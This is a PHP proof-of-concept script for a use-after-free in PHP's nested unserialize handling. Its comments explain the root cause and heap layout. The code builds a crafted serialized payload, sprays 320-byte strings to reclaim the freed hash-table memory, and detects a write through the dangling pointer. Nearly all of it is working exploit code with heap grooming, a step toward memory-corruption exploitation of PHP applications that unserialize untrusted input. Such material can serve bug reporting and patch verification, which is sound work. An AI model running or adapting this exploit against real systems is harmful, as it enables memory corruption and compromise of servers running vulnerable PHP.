<?php
// 20518 var_dtor_entries heap reclamation PoC
//
// Root cause: nested unserialize (level>1) stores retval in var_dtor_entries
// via var_tmp_var (var.c:1455), then php_var_unserialize_internal (:892)
// calls var_push(rval) which registers a pointer to the HASH TABLE SLOT
// (arData[k].val) in shared var_entries.  var_destroy's forward loop frees
// inner arrays (i_zval_ptr_dtor → zend_array_destroy), which frees arData.
// A later R:N back-reference resolves the dangling arData pointer through
// var_access, triggering a use-after-free.
//
// ASAN confirms: heap-use-after-free READ of size 1 at offset 72 inside
// 320-byte freed region.  The region is an inner array's arData, freed at
// zend_array_destroy:1869 during var_destroy:308.
//
// Mixed hash table with nTableSize=8:
//   HT_SIZE_TO_MASK(8) = -(8+8) = -16
//   HT_HASH_SIZE(-16)  = 16 × sizeof(uint32_t) = 64
//   HT_DATA_SIZE(8)    = 8 × sizeof(Bucket) = 256
//   Total = 320 bytes  → Zend MM bin #16 (320)
//
// Spray: _ZSTR_STRUCT_SIZE(295) = 24+295+1 = 320  → exact bin 320 match.
//
// ZVAL_NEW_REF write lands at Bucket[0].val within the reclaimed arData:
//   Z_REF_P  → alloc offset 64  → string val[40]-val[47]  (8-byte ref ptr)
//   Z_TYPE_INFO_P → alloc offset 72 → string val[48]-val[51] (IS_REFERENCE_EX)
//
// var_entries layout (5 entries per X __destruct):
//   0–256:         outer array retval + 256 element values
//   257+5k (R:258+5k): X #k inner#1 retval     → dtor entry (freed with chunk)
//   258+5k (R:259+5k): X #k inner#1 arData[0]  → freed 320B ← TARGET
//   259+5k (R:260+5k): X #k inner#2 retval     → dtor entry
//   260+5k (R:261+5k): X #k inner#2 arData[0]  → freed 320B ← TARGET
//   261+5k (R:262+5k): X #k inner#2 arData[0]  → same slot as above
//
// Expected:
//   ASAN (USE_ZEND_ALLOC=0): heap-use-after-free on arData read at :910
//   Release without spray:   crash / heap corruption (bin 320 free-list clobber)
//   Release with spray:      clean exit, spray string modified at val[40+]

error_reporting(0);

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;

    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static int $survived = 0;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $canary_hex = getenv('RECLAIM_CANARY');
            $canary = $canary_hex ? hex2bin($canary_hex) : '';
            $base = str_repeat("\x00", 295);
            if ($canary !== '' && $canary !== false) {
                for ($j = 0; $j < strlen($canary) && (40 + $j) < 48; $j++) {
                    $base[40 + $j] = $canary[$j];
                }
            }
            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
            fwrite(STDERR, "[+] spray: 8000 × 320B strings (Probe #"
                . self::$p_count . ")\n");
        }

        foreach ([259, 261,  264, 266,  269, 271,  274, 276,
                  279, 281,  284, 286,  289, 291,  294, 296] as $r) {
            @unserialize("a:1:{i:0;R:$r;}");
        }
        self::$survived++;
    }
}

$n = 128;
$payload = "a:" . ($n * 2) . ":{";
for ($i = 0; $i < $n; $i++) {
    $payload .= "i:$i;O:1:\"X\":0:{}";
    $payload .= "i:$i;i:0;";
}
$payload .= "}";

fwrite(STDERR, "[*] 20518 var_dtor_entries reclamation PoC\n");
fwrite(STDERR, "[*] 128 X objects, arData R:259+ probes, 320B spray\n\n");

$r = @unserialize($payload);

fwrite(STDERR, "\n[*] X=" . X::$x_count
    . "  Probe=" . Probe::$p_count
    . "  spray=" . count(X::$spray)
    . "  survived=" . Probe::$survived . "\n");

$corrupted = 0;
$hit_detail = '';
foreach (X::$spray as $idx => $s) {
    for ($off = 8; $off < 295; $off++) {
        if ($s[$off] !== "\x00") {
            $corrupted++;
            if ($corrupted <= 5) {
                $hit_detail .= "  spray[$idx] val[$off]=0x"
                    . bin2hex($s[$off])
                    . "  region val[40..55]: " . bin2hex(substr($s, 40, 16)) . "\n";
            }
            break;
        }
    }
}

if ($corrupted > 0) {
    fwrite(STDERR, "\n[!] ZVAL_NEW_REF write-through detected in $corrupted string(s):\n"
        . $hit_detail);
    fwrite(STDERR, "[+] RECLAMATION CONFIRMED: dangling arData pointer wrote into sprayed bin-320 slot\n");
} elseif (Probe::$survived > 0) {
    fwrite(STDERR, "[+] " . Probe::$survived
        . " probe(s) survived — no crash through freed arData\n");
    fwrite(STDERR, "    (write may have landed outside spray coverage)\n");
} else {
    fwrite(STDERR, "[-] no probes executed (check Probe threshold)\n");
}
